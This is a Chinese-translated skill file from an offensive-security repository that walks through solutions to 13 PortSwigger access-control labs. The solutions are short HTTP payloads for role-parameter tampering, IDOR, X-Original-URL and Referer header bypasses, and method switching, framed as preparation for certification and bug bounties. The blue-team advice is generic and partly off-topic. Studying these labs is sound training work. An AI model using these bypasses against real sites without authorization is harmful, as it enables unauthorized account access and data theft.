---
name: Access Control — Complete Deep Dive
title: 访问控制 —— 完整深入解析
description: PortSwigger 完整深入解析，针对每一种实验变体提供精确的 Payload，并包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/access-control/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 访问控制 —— 完整深入解析

> **深入解析实验手册** —— 覆盖每一种 PortSwigger 实验变体，包含精确的 Payload、
> 绕过技术以及零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金挖掘
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用程序行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试，绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：未受保护的管理面板 🟢 学徒
`/robots.txt` 泄露了 `/administrator-panel`。直接访问即可。
---

### 实验 2：不可预测的 URL 管理面板 🟢 学徒
检查页面源代码/JS，寻找泄露的管理员 URL：`adminPanelTag.setAttribute('href', '/admin-abcd1234');`
---

### 实验 3：通过请求参数控制角色 🟢 学徒
```http
Cookie: session=xxx; Admin=true
```
将 `Admin=false` 改为 `Admin=true`，或使用 `roleid=2`。
---

### 实验 4：在个人资料中修改角色 🟢 学徒
```json
{"email":"a@b.com","roleid":2}
```
在资料更新 JSON 请求中添加 `roleid`（批量赋值）。
---

### 实验 5：请求参数中的用户 ID 🟢 学徒
```http
GET /my-account?id=carlos HTTP/1.1
```
---

### 实验 6：不可预测的用户 ID 🟡 从业者
在博客文章/评论中找到受害者的 GUID，然后访问：`/my-account?id=VICTIM-GUID`。
---

### 实验 7：重定向中的数据泄露 🟡 从业者
```http
GET /my-account?id=carlos HTTP/1.1
```
响应正文在 302 重定向触发之前就包含了 API 密钥。
---

### 实验 8：密码泄露 🟡 从业者
`/my-account?id=administrator` —— 密码在掩码输入字段中可见（查看源代码）。
---

### 实验 9：IDOR 🟢 学徒
```http
GET /download-transcript/2.txt HTTP/1.1
```
将 `1.txt` 改为 `2.txt` 等，即可下载其他用户的聊天记录。
---

### 实验 10：基于 URL 的访问控制绕过 🟡 从业者
```http
GET /?username=carlos HTTP/1.1
X-Original-URL: /admin/delete
```
前端阻止 `/admin/*`，但后端会处理 `X-Original-URL` 头。
---

### 实验 11：基于方法的访问控制绕过 🟡 从业者
```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
```
将 POST 改为 GET —— 访问控制仅应用于 POST 方法。
---

### 实验 12：多步骤流程中某一步缺少访问控制 🟡 从业者
直接跳到第 3 步（确认），而不经过受保护的第 1 步和第 2 步。
---

### 实验 13：基于 Referer 的访问控制 🟡 从业者
```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Referer: https://TARGET/admin
```
服务器仅检查 Referer 是否包含 `/admin`。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建能够掩盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞串联以实现升级
5. 尝试编码变体：URL、双重 URL、Unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配 WAF。 |


## 输出格式
```
漏洞深入解析报告
==============================
目标向量：[端点]
绕过技术：[绕过原理说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署稳健的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/access-control/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
